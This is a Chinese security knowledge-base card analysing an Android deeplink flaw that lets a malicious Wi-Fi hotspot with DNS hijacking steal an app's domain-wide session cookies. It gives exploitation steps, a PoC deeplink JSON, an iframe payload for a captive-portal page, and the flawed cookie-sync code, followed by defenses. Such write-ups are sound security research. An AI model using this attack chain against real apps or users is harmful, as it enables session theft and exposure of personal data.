---
id: mobile-android-deeplink-http-cookie-sync-dns-hijack-cookie-theft
title: Android deeplink 拉起 H5 且 Cookie 同步不校验 HTTPS：恶意 Wi-Fi DNS 劫持窃取全域名 Cookie
type: scenario
domain: mobile
path: mobile/android
technique: android-deeplink-http-domain-cookie-sync-dns-hijack
tags:
- android
- deeplink
- webview
- cookie
- dns-hijack
- captive-portal
- evil-twin
- credential-theft
- http
- mobile
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V947
  verified_at: '2026-11-18T03:41:25+08:00'
  notes: 已对照原文与图01/02核对：ParseDeepLinkActivity 导出 VIEW+BROWSABLE scheme、getQuery 反序列化 SchemeBean、channelName=h5 取 linkVal 路由 path_activity_zdm_web_browser 到 HybridActivity、syncCookie url.contains(".xxxx.com") 且无 HTTPS 校验、域 Cookie 写入 .xxxx.com/.yying.com、dnsmasq+nginx 劫持 a.xxxx.com 记录 Cookie、captive portal 302 index.html iframe 拉起 deeplink（PoC 与原文逐字一致）均符。图01 hostapd SSID=SZ Airport Free 开放热点，图02 nginx 302 到 http://192.168.1.1/index.html。未验证点：原文域名/包名脱敏为 xxxx.com，且登录 cookie 写入受 isContain_smzdm_com(url) 条件限制（卡内简化为按域写入）；PoC 未本机复跑；App 版本 9.9.10 为环境版本未填 affected_versions。dedup 0.925 候选为 JSBridge 注入链，非同链。
url: /docs/mobile/android/mobile-android-deeplink-http-cookie-sync-dns-hijack-cookie-theft/
draft: false
kb_aliases:
- 恶意 WIFI 攻击 APP
- deeplink 窃取 cookie
- WebView syncCookie 明文 HTTP
- captive portal 拉起 APP
- DNS 劫持 WebView Cookie
- Android 全域名 Cookie 泄露
---

## 一句话结论

App 的导出 deeplink 允许外部指定一个 H5 URL，拉起 HybridActivity 后会先调用 `syncCookie()` 把 `.xxxx.com`、`.yying.com` 的全域名 Cookie 写入 WebView CookieManager，且只校验 URL 是否包含域名、不校验 HTTPS；攻击者用开放热点 + DNS 劫持把 `http://a.xxxx.com/...` 解析到自己的服务器，WebView 以明文 HTTP 访问时就会把域 Cookie 全部带出，攻击者在访问日志中直接拿到会话 Cookie。

## 原理

- **入口：导出 deeplink 解析任意 JSON**：Manifest 中 `ParseDeepLinkActivity` 带 `BROWSABLE` 的 VIEW intent-filter 与自定义 `scheme`；`onCreate` 取 `getIntent().getData()` 的 query，`SCHEME_GETURLJSON()` 把 query 反序列化成 `SchemeBean`，按 `channelName` 派发。`channelName=h5` 分支取出 `linkVal` 作为 URL，经路由 `path_activity_zdm_web_browser`（`group_route_browser`）拉起 `HybridActivity`。
- **Cookie 同步不校验 scheme**：`HybridActivity.onCreate` 初始化 WebView 并调用 presenter 同步 Cookie；`syncCookie(url, false)` 的判断只有 `!TextUtils.isEmpty(url) && url.contains(".xxxx.com")`，没有任何 HTTPS 校验。随后把 `Na.a(true)` 得到的登录态 Map（sess、ab_test 等，值做了可逆编码）逐个 `CookieManager.setCookie(".xxxx.com", ...)`，并把同样的键值写到 `.yying.com`。
- **为什么危害成立**：Cookie 被设置为 `.xxxx.com` 的**域级 Cookie**，WebView 随后 `loadUrl(linkVal)` 时浏览器内核会按域自动附带；由于允许 `http://`，攻击者只要控制该域名子域的解析（同一 WiFi 下 DNS 劫持或恶意热点），明文请求就携带全部域 Cookie 打到攻击者服务器，无需 JS 接口、无需 XSS。
- **为什么选择恶意 Wi-Fi**：移动端无法直接改目标域名解析，但公共开放 WiFi 场景下攻击者能同时控制 DHCP/DNS。攻击者伪造与场景相符的 SSID（如 `SZ Airport Free`），用户连上后自动完成整条链：系统连通性探测 → captive portal 页面 → 浏览器拉起 deeplink → App 内 WebView 带 Cookie 访问被劫持域名。
- **captive portal 自动拉起**：华为等 Android 设备联网评估会访问 `connectivitycheck.platform.hicloud.com`；把该域名解析到网关并让 nginx 返回 302 到本地 `index.html`，页面里放 iframe 触发自定义 scheme，即可无交互拉起 App 的 deeplink Activity。

## 触发条件

- App 导出 deeplink Activity，存在把外部 URL 传入 WebView 的 H5 通道（本例 `channelName=h5` + `linkVal`）。
- WebView 加载前会同步域 Cookie，且同步逻辑只做域名包含判断、不限制 HTTPS/主机白名单。
- 攻击者与受害者接入同一网络（开放热点或已控制 DNS），能伪造目标域名解析。
- 目标用户已登录 App（存在有效 Cookie）。

## 利用步骤

1. 搭建恶意热点：Kali + hostapd（开放认证，SSID 仿冒机场/商场名）+ dnsmasq（DHCP 与 DNS）+ nginx。
2. dnsmasq 把目标子域 `a.xxxx.com` 解析到外网 VPS，VPS nginx 的 access_log 记录请求行与 Cookie 头。
3. 配置 captive portal：把 `connectivitycheck.platform.hicloud.com` 解析到本地网关，nginx 返回 302 到 `index.html`；页面中放 iframe，src 为自定义 scheme + URL 编码后的 JSON deeplink。
4. 用户接入热点后系统浏览器自动弹出 portal 页，iframe 拉起 App；App 解析 deeplink，`h5` 通道把 `linkVal`（`http://a.xxxx.com/jsloop.html`）载入 WebView，并先把 `.xxxx.com` 域 Cookie 写入 CookieManager。
5. WebView 以 HTTP 访问被劫持的 `a.xxxx.com`，Cookie 头随请求发到攻击者 nginx，日志中得到 sess 等 Cookie。
6. 用窃取的 Cookie 调用业务接口（若接口有客户端签名，还需复算 sign，见关联签名卡），读取手机号、收货地址、生日等个人信息。

## PoC

deeplink JSON（URL 编码前）：

```json
{"channelName":"h5","linkVal":"http://a.xxxx.com/jsloop.html"}
```

captive portal 页面中的拉起代码：

```html
<iframe src="scheme://test?%7B%22channelName%22%3A%22h5%22%2C%22linkVal%22%3A%22http%3A%2F%2Fa.xxxx.com%2Fjsloop.html%22%7D"></iframe>
```

nginx 侧只需在 `location /` 中把未知路径 302 到 portal 页，并在被劫持域名的 server 段开启 access_log；App 侧关键代码形态：

```java
// 同步 Cookie：仅检查域名包含，未检查 https
if (!TextUtils.isEmpty(url) && url.contains(".xxxx.com")) {
    CookieManager cm = CookieManager.getInstance();
    for (Map.Entry e : Na.a(true).entrySet()) {
        cm.setCookie(".xxxx.com", e.getKey() + "=" + Na.a((String) e.getValue()) + ";");
    }
}
// HybridActivity 随后 loadUrl(linkVal)，http 与 https 均放行
```

## 变体与关联

- 同一入口可被用于钓鱼（把 linkVal 指向伪造登录页）或在 WebView 有 JSBridge 时进一步窃取令牌（见 JSBridge 任意 origin 卡）；本链只依赖 Cookie 自动携带，不依赖 JS 接口。
- 若 App 强制 HTTPS 但使用自定义证书校验缺失，仍可配合热点证书劫持；本链是更简单的"直接允许 http"。
- 若 Cookie 同步改为根域 `.xxxx.com`，所有子域（包括可被第三方托管/接管的子域）都会收到该 Cookie，放大攻击面。

## 检测与防御

- deeplink 中的 URL 必须强制 HTTPS，并对 host 做白名单；不接受任意外部 URL 进入 WebView。
- Cookie 同步前校验目标 URL 的 scheme 与 host 完全匹配（而非 `contains`），禁止把登录态写入根域；敏感 Cookie 加 `Secure`、`HttpOnly`。
- WebView 设置 `setMixedContentMode(NEVER_ALLOW)`、禁用明文流量（`android:usesCleartextTraffic="false"`、network security config）。
- 检测：服务端对同一 Cookie 的异地/异常 UA 快速复用告警；App 侧监控 WebView 加载非白名单域名。
